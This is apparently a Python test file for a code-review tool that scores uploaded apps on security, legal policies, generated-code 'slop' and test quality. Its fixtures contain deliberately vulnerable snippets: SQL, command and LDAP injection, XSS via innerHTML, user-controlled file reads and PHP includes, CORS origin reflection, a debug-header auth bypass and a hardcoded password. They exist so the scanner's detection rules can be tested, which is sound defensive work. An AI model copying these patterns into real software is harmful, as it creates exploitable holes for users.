        by_id = {c["id"]: c for c in _lr.review(root)["checks"]}
        check("legal review flags a missing privacy policy on a UI app",
              by_id["privacy-policy-linked"]["status"] == "issue",
              str(by_id.get("privacy-policy-linked"))[:200])
        (root / "privacy.md").write_text("# Privacy\nContact: support@example.com\n", encoding="utf-8")
        (root / "terms.md").write_text("# Terms\n", encoding="utf-8")
        (root / "index.html").write_text(
            "<html><body><a href='/privacy'>Privacy</a> <a href='/terms'>Terms</a> "
            "<a href='/contact'>Contact</a></body></html>", encoding="utf-8")
        by2 = {c["id"]: c for c in _lr.review(root)["checks"]}
        check("legal review passes linked privacy policy and terms",
              by2["privacy-policy-linked"]["status"] == "pass" and by2["terms-linked"]["status"] == "pass",
              str({k: by2[k]["status"] for k in ("privacy-policy-linked", "terms-linked")}))
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "a.js").write_text(
            "app.use(session({ secret: 'abc12345' }));\nchild_process.spawn('x', [], { shell: true });\n",
            encoding="utf-8")
        hits = {f.get("fix_rule") for f in _le.rule_scan(_le.source_files(root), root)}
        check("new rules fire directly (session secret, shell:true)",
              {"express-session-secret", "spawn-shell-true"} <= hits, str(hits)[:200])

    # The reference material behind the legal criteria must not be exposed:
    # nothing in the shipped app may name or contain it, and no PDF ships.
    needles = ["mayan" + "kshah", "Security" + "-Audit-mayank", "Pre-Launch" + "-Security"]
    leaked = []
    for cand in APP_DIR.rglob("*"):
        if cand.is_dir() or "tests" in cand.parts:
            continue
        if cand.suffix.lower() == ".pdf":
            leaked.append(str(cand))
            continue
        if cand.suffix.lower() not in {".py", ".js", ".html", ".css", ".md", ".svg", ".json"}:
            continue
        try:
            body = cand.read_text(encoding="utf-8", errors="ignore")
        except OSError:
            continue
        if any(n in body for n in needles):
            leaked.append(str(cand))
    check("no reference audit document is shipped or named anywhere in the app",
          not leaked, str(leaked)[:220])

    # ---- quality meters: computed per app, never seeded -----------------------
    section("quality meters (security / legal / AI slop / test / overall)")
    import meters as _meters  # noqa: PLC0415
    import slop_review as _slop  # noqa: PLC0415

    check("meters: empty evidence measures nothing (None, not a number)",
          _meters.compute(0, {}, None, None) == {"security": None, "legal": None, "ai_slop": None, "test": None, "overall": None},
          str(_meters.compute(0, {}, None, None)))
    check("meters: security weights severities, clean codebase is 100",
          _meters.security_score(50, {}) == 100
          and _meters.security_score(50, {"critical": 1, "high": 1, "medium": 1, "low": 1}) == 100 - 12 - 7 - 3 - 1,
          str(_meters.security_score(50, {"critical": 1, "high": 1, "medium": 1, "low": 1})))
    check("meters: legal is the pass share, needs-review counts half",
          _meters.legal_score({"pass": 6, "issue": 2, "needs-review": 2}) == 70,
          str(_meters.legal_score({"pass": 6, "issue": 2, "needs-review": 2})))
    check("meters: overall blends 40/20/20/20 and renormalises when one is unmeasured",
          _meters.overall_score(80, 60, 20, 90) == round(0.4 * 80 + 0.2 * 60 + 0.2 * 80 + 0.2 * 90)
          and _meters.overall_score(80, 60, 20) == round((0.4 * 80 + 0.2 * 60 + 0.2 * 80) / 0.8)
          and _meters.overall_score(80, None, None) == 80
          and _meters.overall_score(None, None, 30) == 70,
          f"{_meters.overall_score(80, 60, 20, 90)} / {_meters.overall_score(80, 60, 20)} / {_meters.overall_score(80, None, None)} / {_meters.overall_score(None, None, 30)}")
    check("meters: different evidence gives different overalls (computed, not seeded)",
          _meters.overall_score(95, 90, 5) != _meters.overall_score(40, 30, 70),
          "identical outputs for different inputs")

    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "app.py").write_text(
            '"""Order lookup."""\nimport sqlite3\n\nfrom fastapi import FastAPI\n\napp = FastAPI()\n\n\n'
            '@app.get("/orders/{oid}")\ndef get_order(oid: int):\n'
            '    conn = sqlite3.connect("shop.db")\n'
            '    row = conn.execute("SELECT id FROM orders WHERE id = ?", (oid,)).fetchone()\n'
            '    return {"id": row[0]} if row else {"error": "not found"}\n', encoding="utf-8")
        clean_slop = _slop.review(root)
        check("slop review: clean code scores (near) zero",
              clean_slop["available"] and (clean_slop["score"] or 0) <= 10,
              f"score={clean_slop['score']} points={clean_slop['points']}")
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "app.py").write_text(
            "# Import necessary libraries\nimport os\nimport sys\n\n"
            "# TODO: connect real DB\n# FIXME: slow path\n"
            "users = [{'name': 'John Doe', 'email': 'john.doe@example.com'}]\n"
            "mockData = [{'title': 'Lorem ipsum dolor sit amet'}]\n"
            "api_key = 'YOUR_API_KEY_HERE'\n"
            "pic = 'https://picsum.photos/800/600'\n"
            "# As an AI, the rest of the code would handle payments similarly (implementation omitted)\n"
            "print('debug', users)\nprint('starting')\nprint('auth', api_key)\nprint('done')\n", encoding="utf-8")
        bad_slop = _slop.review(root)
        check("slop review: generated-looking code scores high with evidence",
              (bad_slop["score"] or 0) >= 35 and bad_slop["points"] > 0
              and any(s.get("file") and s.get("line") for s in bad_slop["signals"]),
              f"score={bad_slop['score']} points={bad_slop['points']} signals={len(bad_slop['signals'])}")
        clean_cmp = _slop.review(Path(td) / "nothing-here")
        check("slop review: missing tree measures nothing instead of inventing a score",
              clean_cmp["available"] is False and clean_cmp["score"] is None, str(clean_cmp)[:120])

    def wait_pipeline(actor, cid, limit=180.0):
        dl = time.time() + limit
        doc = None
        while time.time() < dl:
            _, doc = actor.get(f"/api/chats/{cid}")
            ar = (doc or {}).get("agent_run") or {}
            rn = ((doc or {}).get("run") or {}).get("status")
            if ar.get("status") == "completed" and rn not in {"running", "queued"}:
                break
            time.sleep(1.0)
        return doc

    # App A: insecure + legally bare + full of AI slop.
    _, chat_a = carol.post("/api/chats", {"title": "Sloppy shop"})
    a_id = chat_id_of(chat_a)
    sloppy_files = {
        "index.html": "<html><head><script src='https://www.googletagmanager.com/gtag/js?id=G-1'></script></head>"
                      "<body><form action='/signup'><input name='email'></form></body></html>",
        "app.py": (
            "import os\nimport sys\n\n"
            "# TODO: wire up the real database\n# FIXME: payments are not finished\n"
            "PASSWORD = 'hunter2secret123'\n"
            "users = [{'name': 'John Doe', 'email': 'john.doe@example.com', 'password': PASSWORD}]\n"
            "mockData = [{'title': 'Lorem ipsum dolor sit amet'}]\n"
            "api_key = 'YOUR_API_KEY_HERE'\n"
            "pic = 'https://picsum.photos/seed/a/800/600'\n"
            "# As an AI, the rest of the code would handle checkout similarly (implementation omitted)\n"
            "print('debug users', users)\nprint('starting up')\nprint('authenticating')\nprint('ready')\n"
        ),
        "src/pay.js": (
            "try { charge(card); } catch (e) {}\n"
            "console.log('charging');\nconsole.log('retrying');\nconsole.log('almost');\nconsole.log('done');\n"
            "const stripe = require('stripe')(key);\n"
            "mailer.sendMail({ to: user.email, subject: 'Hi' });\n"
        ),
    }
    status, res = carol.upload(a_id, "sloppy.zip", make_zip(sloppy_files))
    check("sloppy fixture uploaded", status == 200 and bool(a_id), f"{status} {str(res)[:100]}")
    doc_a = wait_pipeline(carol, a_id)
    check("sloppy app pipeline completed", ((doc_a or {}).get("agent_run") or {}).get("status") == "completed",
          str(((doc_a or {}).get("agent_run") or {}).get("status")))
    cats_a = {(f.get("category") or "") for f in ((doc_a or {}).get("findings") or [])}
    check("slop findings recorded under the ai-slop category",
          "ai-slop" in cats_a, str(sorted(cats_a))[:200])
    _, rep_a_resp = carol.get(f"/api/report/{a_id}")
    rep_a = rep_a_resp.get("report") if isinstance(rep_a_resp, dict) and "report" in rep_a_resp else rep_a_resp
    m_a = (rep_a or {}).get("meters") or {}
    check("sloppy app: AI-slop meter is high", int(m_a.get("ai_slop") or 0) >= 35, str(m_a)[:200])
    check("sloppy app: legal meter reflects the missing policies/consent",
          m_a.get("legal") is not None and int(m_a["legal"]) <= 60, str(m_a)[:200])
    check("sloppy app: security meter counts only security findings",
          isinstance(m_a.get("security"), int) and m_a["security"] < 100, str(m_a)[:200])
    # Recompute the security meter independently from the chat's findings -
    # the report number must be reproducible from evidence, not stored magic.
    sec_counts = {}
    for f in ((doc_a or {}).get("findings") or []):
        if (f.get("source") in {"legal", "ai-slop", "test-review", "ui-review", "build-quality", "idea-validation", "chaos-tester"} or f.get("category") in {"ai-slop", "test-performance", "build-quality", "idea-validation", "chaos"}
                or f.get("false_positive") or f.get("fix_status") in {"fixed", "patched", "verified"}):
            continue
        sev = str(f.get("severity") or "info").lower()
        sec_counts[sev] = sec_counts.get(sev, 0) + 1
    files_a = int(((rep_a or {}).get("scope") or {}).get("files_scanned") or 0)
    check("sloppy app: security meter reproducible from findings",
          m_a.get("security") == _meters.security_score(files_a, sec_counts),
          f"report={m_a.get('security')} recomputed={_meters.security_score(files_a, sec_counts)} counts={sec_counts} files={files_a}")
    check("sloppy app: overall is the documented blend of its meters",
          m_a.get("overall") == _meters.overall_score(m_a.get("security"), m_a.get("legal"), m_a.get("ai_slop"), m_a.get("test")),
          str(m_a)[:200])

    # App B: same upload flow, clean code, linked policies - meters must differ.
    _, chat_b = carol.post("/api/chats", {"title": "Careful shop"})
    b_id = chat_id_of(chat_b)
    clean_files = {
        "src/app.js": (
            "const cors = require('cors');\nconst express = require('express');\n"
            "const bcrypt = require('bcrypt');\n"
            "const app = express();\n"
            "app.use(cors({ origin: 'https://app.mycompany.com' }));\n"
            "app.post('/signup', async (req, res) => {\n"
            "  const hash = await bcrypt.hash(req.body.password, 12);\n"
            "  await db.run('INSERT INTO users(email, password_hash) VALUES (?, ?)', [req.body.email, hash]);\n"
            "  res.cookie('sid', token, { secure: true, httpOnly: true, sameSite: 'lax' });\n"
            "  res.status(201).json({ ok: true });\n});\n"
            "app.get('/api/account/export-my-data', requireAuth, exportData);\n"
            "app.delete('/api/account/delete-account', requireAuth, deleteAccount);\n"
        ),
        "src/Footer.jsx": (
            "export default function Footer() {\n  return (<footer>\n"
            "    <a href=\"/privacy\">Privacy Policy</a> <a href=\"/terms\">Terms</a>\n"
            "    <a href=\"/cookies\">Cookie Policy</a> <a href=\"/accessibility\">Accessibility statement (WCAG 2.1 AA)</a>\n"
            "    <a href=\"/contact\">Contact</a> <a href=\"mailto:support@mycompany.com\">support@mycompany.com</a>\n"
            "  </footer>);\n}\n"
        ),
        "pages/privacy.md": "# Privacy Policy\nLast updated: 2026-01-15\n"
                            "We retain account data for 90 days, then it is auto-deleted. "
                            "Security contact: security@mycompany.com\n"
                            "Privacy contact: privacy@mycompany.com\n"
                            "Our subprocessors and service providers (hosting, email delivery) process data on our instructions.\n"
                            "Our service is not directed at children under 16, and we delete accounts found to be under-age.\n"
                            "If we confirm a personal data breach, we will notify affected users within 72 hours.\n"
                            "Data may be transferred outside your country to our servers under standard contractual clauses.\n"
                            "Complaints: contact our grievance officer or your data protection authority.\n"
                            "Registered office: 14 Linking Road, Bandra West, Mumbai.\n"
                            "We respond to data rights requests within 30 days. "
                            "You can withdraw consent at any time as easily as you gave it, from cookie settings in the footer. "
                            "We collect health information only with your explicit consent. "
                            "You may object to decisions based solely on automated processing and request human review.\n",
        "pages/terms.md": "# Terms of Service\nYou must be at least 18 years old, or have parental consent.\n"
                          "These terms are governed by the laws of India, and the courts of New Delhi have exclusive jurisdiction.\n"
                          "The service is provided as is, without warranty. Our liability is limited to the amount you paid in the last 12 months.\n"
                          "We may suspend or terminate accounts that misuse the service or breach these terms.\n"
                          "By creating an account you accept these terms.\n"
                          "We will notify you of material changes to these terms before they take effect.\n"
                          "If your account is suspended you may appeal within 30 days and request human review.\n"
                          "Third-party open-source licenses are listed on our attribution page.\n",
        "pages/cookies.md": "# Cookie Policy\nWe set a session cookie (sid) strictly required to sign you in.\n"
                            "Open cookie settings or manage consent preferences at any time from the footer.\n",
        "LICENSE": "MIT License\n\nPermission is hereby granted, free of charge, to any person obtaining a copy of this software.\n",
    }
    status, res = carol.upload(b_id, "clean.zip", make_zip(clean_files))
    check("clean fixture uploaded", status == 200 and bool(b_id), f"{status} {str(res)[:100]}")
    doc_b = wait_pipeline(carol, b_id)
    check("clean app pipeline completed", ((doc_b or {}).get("agent_run") or {}).get("status") == "completed",
          str(((doc_b or {}).get("agent_run") or {}).get("status")))
    _, rep_b_resp = carol.get(f"/api/report/{b_id}")
    rep_b = rep_b_resp.get("report") if isinstance(rep_b_resp, dict) and "report" in rep_b_resp else rep_b_resp
    m_b = (rep_b or {}).get("meters") or {}
    check("clean app: AI-slop meter is low", m_b.get("ai_slop") is not None and int(m_b["ai_slop"]) <= 15, str(m_b)[:200])
    check("clean app: legal meter is high (policies linked, deletion present)",
          m_b.get("legal") is not None and int(m_b["legal"]) >= 80, str(m_b)[:200])
    check("clean app: security meter is high", m_b.get("security") is not None and int(m_b["security"]) >= 85, str(m_b)[:200])
    check("different apps get different meters (nothing seeded)",
          (m_a.get("overall") is not None and m_b.get("overall") is not None
           and int(m_b["overall"]) > int(m_a["overall"])
           and int(m_b["ai_slop"]) < int(m_a["ai_slop"])
           and int(m_b["legal"]) > int(m_a["legal"])),
          f"sloppy={m_a} clean={m_b}")
    stored_b = (doc_b or {}).get("meters") or {}
    check("chat stores its own meters for the dashboard",
          stored_b.get("overall") is not None and stored_b.get("overall") == m_b.get("overall"),
          f"stored={stored_b} report={m_b}")
    status, md_b = carol.get(f"/api/report/{b_id}/md")
    check("markdown report shows the quality meters",
          status == 200 and "Quality meters:" in str(md_b), str(md_b)[:100])
    status, dash_c = carol.get("/api/dashboard")
    dm = (dash_c or {}).get("meters") or {}
    check("dashboard meters present and internally consistent",
          dm.get("legal") is not None and dm.get("ai_slop") is not None and dm.get("test") is not None
          and dm.get("overall") == _meters.overall_score(dm.get("security"), dm.get("legal"), dm.get("ai_slop"), dm.get("test")),
          str(dm)[:220])

    # ---- test & performance review, flow rules, legal/slop depth -------------
    section("test & performance review (Test meter), flow rules, deeper legal/slop")
    import test_review as _testrev  # noqa: PLC0415
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "app.py").write_text(
            "def get_user(db, uid):\n    return db.execute('SELECT id FROM users WHERE id = ?', (uid,)).fetchone()\n\n"
            "def list_users(db):\n    return db.execute('SELECT id FROM users LIMIT 100').fetchall()\n", encoding="utf-8")
        (root / "lib.py").write_text(
            "def add(a, b):\n    return a + b\n\ndef slug(text):\n    return '-'.join(text.lower().split())\n", encoding="utf-8")
        (root / "store.py").write_text(
            "def count_users(db):\n    row = db.execute('SELECT COUNT(*) FROM users').fetchone()\n"
            "    return int(row[0]) if row else 0\n\ndef rename(db, uid, name):\n"
            "    db.execute('UPDATE users SET name = ? WHERE id = ?', (name, uid))\n    db.commit()\n"
            "    return get_user(db, uid)\n", encoding="utf-8")
        tests_dir = root / "tests"; tests_dir.mkdir()
        (tests_dir / "test_app.py").write_text(
            "from app import get_user\nfrom lib import add, slug\n\n"
            "def test_add():\n    assert add(2, 3) == 5\n\n"
            "def test_slug():\n    assert slug('Hello World') == 'hello-world'\n\n"
            "def test_missing(db):\n    assert get_user(db, 999) is None\n", encoding="utf-8")
        (root / "README.md").write_text("# Shop\nRun: pip install -r requirements.txt\n", encoding="utf-8")
        (root / "package-lock.json").write_text("{}\n", encoding="utf-8")
        (root / ".gitignore").write_text("node_modules/\n.env\n", encoding="utf-8")
        (root / ".env.example").write_text("DATABASE_URL=\n", encoding="utf-8")
        (root / "CHANGELOG.md").write_text("# Changelog\n\n## 1.0.0\n- Initial release\n", encoding="utf-8")
        (root / ".nvmrc").write_text("20\n", encoding="utf-8")
        wf = root / ".github" / "workflows"; wf.mkdir(parents=True)
        (wf / "ci.yml").write_text("name: ci\non: [push]\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - run: pytest\n", encoding="utf-8")
        (root / ".github" / "dependabot.yml").write_text("version: 2\nupdates:\n  - package-ecosystem: npm\n    directory: /\n    schedule:\n      interval: weekly\n", encoding="utf-8")
        good_t = _testrev.review(root)
        check("test review: well-tested project scores high with every subscore measured",
              good_t["available"] and good_t["score"] is not None and good_t["score"] >= 70
              and good_t["test_cases"] >= 3 and good_t["subscores"]["performance"] == 100
              and good_t["subscores"]["tests"] is not None and good_t["subscores"]["health"] == 100,
              f"score={good_t.get('score')} sub={good_t.get('subscores')} cases={good_t.get('test_cases')}")
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "app.py").write_text(
            "import time\n\ndef load(db, ids):\n    out = []\n    for i in ids:\n"
            "        out.append(db.execute('SELECT * FROM orders').fetchall())\n    return out\n\n"
            "def slow():\n    time.sleep(2)\n    return 'ok'\n", encoding="utf-8")
        bad_t = _testrev.review(root)
        types_b = {s["type"] for s in bad_t["signals"]}
        check("test review: untested slow code scores low and names the patterns",
              bad_t["available"] and bad_t["score"] is not None and bad_t["score"] <= 60
              and "loop-io" in types_b and "unbounded" in types_b,
              f"score={bad_t.get('score')} types={sorted(types_b)}")
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "a.js").write_text(
            "app.post('/x', (req, res) => {\n"
            "  const name = req.body.name;\n"
            "  db.query('SELECT * FROM users WHERE name = ' + name);\n"
            "  exec('convert ' + req.query.file);\n"
            "  el.innerHTML = location.search;\n"
            "  res.sendFile(req.query.path);\n"
            "});\n", encoding="utf-8")
        import local_engine as _le  # noqa: PLC0415
        hits = _le.rule_scan(_le.source_files(root), root)
        rules_hit = {h.get("fix_rule") for h in hits}
        check("flow rules catch request-data-to-sink exploit paths",
              {"sqli-flow", "command-flow", "xss-flow", "file-read-flow"} <= rules_hit,
              str(sorted(r for r in rules_hit if r and "flow" in r)))
    import legal_review as _legal  # noqa: PLC0415
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "index.html").write_text(
            '<html><head><title>Shop</title><script src="https://www.googletagmanager.com/gtm.js"></script></head>'
            '<body><a href="/privacy">Privacy</a> <a href="/terms">Terms</a></body></html>', encoding="utf-8")
        legal_out = _legal.review(root)
        by_id = {c["id"]: c["status"] for c in legal_out["checks"]}
        check("legal review: cookie-policy and license checks present with sane verdicts",
              by_id.get("cookie-policy-linked") == "issue" and by_id.get("license-file") == "needs-review",
              str(by_id))
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "a.js").write_text("function f() {\n  debugger;\n  alert('hi');\n  return 1;\n}\n", encoding="utf-8")
        slop2 = _slop.review(root)
        stypes = {s["type"] for s in slop2["signals"]}
        check("slop review: debugger/alert leftovers are flagged",
              "debugger-statement" in stypes and "alert-leftover" in stypes,
              str(sorted(stypes)))

    # ---- supabase backend -----------------------------------------------------
    # ---- wave-10: deeper engines (rules, legal, slop, test review) ----
    section("wave-10: deeper cyber/legal/slop/test engines")
    import legal_review as _lr10  # noqa: PLC0415
    import local_engine as _le10  # noqa: PLC0415
    import slop_review as _slop10  # noqa: PLC0415
    import test_review as _tr10  # noqa: PLC0415
    _W10_RULES = {"node-vm-user-code", "php-include-user-input", "cors-origin-reflection",
                  "debug-header-auth-bypass", "forwarded-host-poisoning", "xpath-injection",
                  "ldap-injection", "log-injection-user-input"}
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "vm.js").write_text("const vm = require('vm');\nfunction runSnippet(code) { return vm.runInNewContext(code); }\nconst script = new vm.Script(userInput);\n", encoding="utf-8")
        (root / "include.php").write_text("<?php\ninclude $_GET['page'];\nrequire_once($_POST['mod']);\n", encoding="utf-8")
        (root / "cors.php").write_text("<?php\nheader('Access-Control-Allow-Origin: ' . $_SERVER['HTTP_ORIGIN']);\nheader('Access-Control-Allow-Credentials: true');\n", encoding="utf-8")
        (root / "debug.js").write_text("function skipAuth(req) { return req.headers['x-debug'] === '1'; }\n", encoding="utf-8")
        (root / "host.js").write_text("function resetLink(req, token) {\n  const host = req.headers['x-forwarded-host'];\n  return 'https://' + host + '/password-reset?token=' + token;\n}\n", encoding="utf-8")
        (root / "xpath.py").write_text("def find_user(tree, name):\n    return tree.xpath(f\"//user[name='{name}']\")\n", encoding="utf-8")
        (root / "ldap.py").write_text("def find_user(conn, uid):\n    return conn.search(BASE, f\"(&(uid={uid})(objectClass=*))\")\n", encoding="utf-8")
        (root / "log.js").write_text("logger.info(\"login attempt \" + req.query.user);\n", encoding="utf-8")
        hits10 = {f.get("fix_rule") for f in _le10.rule_scan(_le10.source_files(root), root)}
        check("wave-10 security rules fire on attack patterns",
              _W10_RULES <= hits10, f"missing={sorted(_W10_RULES - hits10)}")
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "vm.js").write_text("const vm = require('vm');\nconst out = vm.runInNewContext('1 + 1');\n", encoding="utf-8")
        (root / "app.php").write_text("<?php\n$pages = ['home' => 'home.php', 'about' => 'about.php'];\ninclude $pages[$_GET['page']] ?? 'home.php';\n", encoding="utf-8")
        (root / "cors.js").write_text("res.setHeader('Access-Control-Allow-Origin', 'https://app.example.com');\n", encoding="utf-8")
        (root / "host.js").write_text("const APP_URL = 'https://app.example.com';\nfunction resetLink(token) { return APP_URL + '/password-reset?token=' + token; }\n", encoding="utf-8")
        (root / "xpath.py").write_text("def find_user(tree, name):\n    return tree.xpath(\"//user[name=$name]\", name=name)\n", encoding="utf-8")
        (root / "ldap.py").write_text("from ldap3.utils.conv import escape_filter_chars\ndef find_user(conn, uid):\n    filt = \"(&(uid=%s)(objectClass=*))\" % escape_filter_chars(uid)\n    return conn.search(BASE, filt)\n", encoding="utf-8")
        (root / "log.js").write_text("logger.info(\"login attempt recorded\");\n", encoding="utf-8")
        hits10c = {f.get("fix_rule") for f in _le10.rule_scan(_le10.source_files(root), root)}
        check("wave-10 security rules stay silent on clean patterns",
              not (hits10c & _W10_RULES), f"false positives={sorted(hits10c & _W10_RULES)}")
    _W10_LEGAL = ["data-controller-roles", "encryption-stated",
                  "subprocessor-change-notice", "data-return-on-termination"]
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "index.html").write_text("<html><head><title>Acme</title></head><body><a href='/privacy'>Privacy</a> <a href='/terms'>Terms</a></body></html>", encoding="utf-8")
        (root / "privacy.html").write_text("<html><head><title>Privacy Policy</title></head><body>\n<h1>Privacy Policy</h1>\n<p>Last updated: 1 December 2026. <a href=\"/terms\">Terms</a></p>\n<p>We act as a data controller for account data. Where we provide services to business customers, we act as a data processor and process personal data on behalf of those customers as controllers, only on their documented instructions.</p>\n<p>All traffic is encrypted in transit with TLS 1.3, and stored data is encrypted at rest using AES-256.</p>\n<p>We use sub-processors to run the service. We will notify customers at least 30 days before adding a new sub-processor, and customers may object during that notice period.</p>\n<p>On termination of your contract, we return your data to you and delete any remaining copies within 30 days.</p>\n<p>Contact privacy@example.com with questions, or write to 1 Example Street.</p>\n</body></html>", encoding="utf-8")
        (root / "terms.html").write_text("<html><head><title>Terms</title></head><body>Terms of service.</body></html>", encoding="utf-8")
        by10 = {c["id"]: c for c in _lr10.review(root)["checks"]}
        check("wave-10 legal checks pass on a complete privacy policy",
              all(by10[i]["status"] == "pass" for i in _W10_LEGAL),
              str({i: by10[i]["status"] for i in _W10_LEGAL}))
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "index.html").write_text("<html><head><title>Acme</title></head><body><a href='/privacy'>Privacy</a> <a href='/terms'>Terms</a></body></html>", encoding="utf-8")
        (root / "privacy.html").write_text("<html><head><title>Privacy Policy</title></head><body><h1>Privacy Policy</h1><p>We care about your privacy. This page describes, in general terms, how information is handled when you use Acme. Questions? Email hello@example.com.</p></body></html>", encoding="utf-8")
        (root / "terms.html").write_text("<html><head><title>Terms</title></head><body>Terms of service.</body></html>", encoding="utf-8")
        by10b = {c["id"]: c for c in _lr10.review(root)["checks"]}
        check("wave-10 legal checks need review without the statements",
              all(by10b[i]["status"] == "needs-review" for i in _W10_LEGAL),
              str({i: by10b[i]["status"] for i in _W10_LEGAL}))
    _W10_SLOP = {"missing-meta-description", "missing-page-title",
                 "generic-alt-text", "target-blank-noopener"}
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "page.html").write_text("<!DOCTYPE html>\n<html><head><script src=\"app.js\"></script></head>\n<body>\n<img src=\"a.png\" alt=\"image\">\n<img src=\"b.png\" alt=\"photo\">\n<a href=\"https://x.example\" target=\"_blank\">Partner</a>\n<a href=\"https://y.example\" target=\"_blank\">Docs</a>\n</body></html>\n", encoding="utf-8")
        types10 = {s["type"] for s in _slop10.review(root)["signals"]}
        check("wave-10 slop signals fire on a bare generated page",
              _W10_SLOP <= types10, f"missing={sorted(_W10_SLOP - types10)}")
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        (root / "page.html").write_text("<!DOCTYPE html>\n<html><head><title>Acme Billing Dashboard</title>\n<meta name=\"description\" content=\"Track invoices, usage and revenue in the Acme billing dashboard.\">\n<script src=\"app.js\"></script></head>\n<body>\n<img src=\"a.png\" alt=\"Bar chart of quarterly revenue by region\">\n<img src=\"b.png\" alt=\"Team collaborating around a whiteboard sketch\">\n<a href=\"https://x.example\" target=\"_blank\" rel=\"noopener noreferrer\">Partner site</a>\n<a href=\"https://y.example\" target=\"_blank\" rel=\"noopener noreferrer\">Documentation</a>\n</body></html>\n", encoding="utf-8")
        types10c = {s["type"] for s in _slop10.review(root)["signals"]}
        check("wave-10 slop signals stay silent on a finished page",
              not (types10c & _W10_SLOP), f"false positives={sorted(types10c & _W10_SLOP)}")
    _W10_TEST = {"routes-untested", "server-boot-in-tests",
                 "database-flush-in-tests", "clock-dependent-tests"}

    def _w10_project(root: Path, test_body: str) -> None:
        (root / "server.js").write_text("const express = require('express');\nconst app = express();\napp.get('/health', (req, res) => res.json({ ok: true }));\napp.post('/api/login', (req, res) => res.json({ user: 'u1' }));\napp.post('/api/orders', (req, res) => res.json({ id: 42 }));\napp.get('/api/users/:id', (req, res) => res.json({ id: req.params.id }));\nmodule.exports = app;\n", encoding="utf-8")
        (root / "util.js").write_text("function total(xs) { return xs.reduce((a, b) => a + b, 0); }\nmodule.exports = { total };\n", encoding="utf-8")
        lib = root / "lib"
        lib.mkdir(exist_ok=True)
        for name in ("store", "validate", "format"):
            lines = "\n".join(f"function {name}{i}(x) {{ return x + {i}; }}" for i in range(12))
            (lib / f"{name}.js").write_text(lines + f"\nmodule.exports = {{ {name}0 }};\n", encoding="utf-8")
        tests = root / "tests"
        tests.mkdir(exist_ok=True)
        (tests / "app.test.js").write_text(test_body, encoding="utf-8")

    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        _w10_project(root, "const { createServer } = require('http');\nconst { total } = require('../util');\nasync function resetDb(db) { await db.collection('users').deleteMany({}); }\ntest('total sums values', () => {\n  expect(total([1, 2, 3])).toBe(6);\n  const day = new Date().toISOString();\n  expect(day.length).toBeGreaterThan(0);\n});\ntest('server boots', async () => {\n  const server = createServer(() => {});\n  expect(server).toBeTruthy();\n  const now = Date.now();\n  expect(now).toBeGreaterThan(0);\n});\n")
        types10t = {s["type"] for s in _tr10.review(root)["signals"]}
        check("wave-10 test-review signals fire on a weak suite",
              _W10_TEST <= types10t, f"missing={sorted(_W10_TEST - types10t)}")
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        _w10_project(root, "const request = require('supertest');\nconst app = require('../server');\nconst { total } = require('../util');\ntest('total sums values', () => {\n  expect(total([1, 2, 3])).toBe(6);\n});\ntest('login returns a user', async () => {\n  const res = await request(app).post('/api/login').send({ user: 'a@b.c' });\n  expect(res.status).toBe(200);\n  expect(res.body.user).toBe('u1');\n});\ntest('health is ok', async () => {\n  const res = await request(app).get('/health');\n  expect(res.body.ok).toBe(true);\n});\n")
        types10tc = {s["type"] for s in _tr10.review(root)["signals"]}
        check("wave-10 test-review signals stay silent on a routed suite",
              not (types10tc & _W10_TEST), f"false positives={sorted(types10tc & _W10_TEST)}")

    section("wave-10: spawning specialists with inherited knowledge")
    import swarm_engine as _sw10  # noqa: PLC0415
    _before_n = len(_sw10.AGENT_ROSTER)
    _parent = next(a for a in _sw10.AGENT_ROSTER if a.get("name") == "Vmwardminster")
    _child = _sw10.spawn_specialist(parent_name="Vmwardminster",
                                    specialty="graphql depth and complexity attacks")
    check("spawned specialist inherits parent tools and lens knowledge",
          _child.get("parent") == "Vmwardminster"
          and set(_parent.get("tools") or []) <= set(_child.get("tools") or [])
          and _child.get("inherited", {}).get("lens_checks", 0) > 0
          and "graphql" in (_child.get("inherited", {}).get("categories") or []),
          str(_child)[:240])
    _child2 = _sw10.spawn_specialist(parent_name="Vmwardminster",
                                     specialty="graphql depth and complexity attacks")
    check("repeated spawns get unique roster names and grow the roster",
          _child2["name"] != _child["name"]
          and len(_sw10.AGENT_ROSTER) == _before_n + 2
          and _child["name"] in {a["name"] for a in _sw10.roster_public()},
          f"{_child['name']} / {_child2['name']}")
    _sw10.ensure_specialists()
    _tally: dict[str, int] = {}
    for _a in _sw10.AGENT_ROSTER:
        for _cat in _sw10.vuln_lenses.classify_lens(_a.get("lens") or ""):
            _tally[_cat] = _tally.get(_cat, 0) + 1
    _thin = {c: _tally.get(c, 0) for c in _sw10.vuln_lenses.category_keys() if _tally.get(c, 0) < 2}
    check("every lens category has at least two specialists after ensure",
          not _thin, str(_thin))

    # ---- wave-11: seven-agent crew focuses ----------------------------------
    section("wave-11: seven-agent crew focuses")
    import build_review as _br11  # noqa: PLC0415
    import idea_review as _ir11  # noqa: PLC0415

    _BUILD_BAD11 = {
        "package.json": "{\"name\": \"x\", \"version\": \"1.0.0\", \"scripts\": {\"test\": \"node --test\"}}\n",
        "server.js": "console.log('x');\n",
        "Dockerfile": "FROM node\nCMD [\"node\", \"server.js\"]\n",
    }
    _BUILD_GOOD11 = {
        "package.json": "{\"name\": \"x\", \"version\": \"1.0.0\", \"engines\": {\"node\": \">=20\"}, \"scripts\": {\"build\": \"node build.js\", \"start\": \"node server.js\", \"test\": \"node --test\"}}\n",
        "package-lock.json": "{}\n",
        "server.js": "console.log('x');\n",
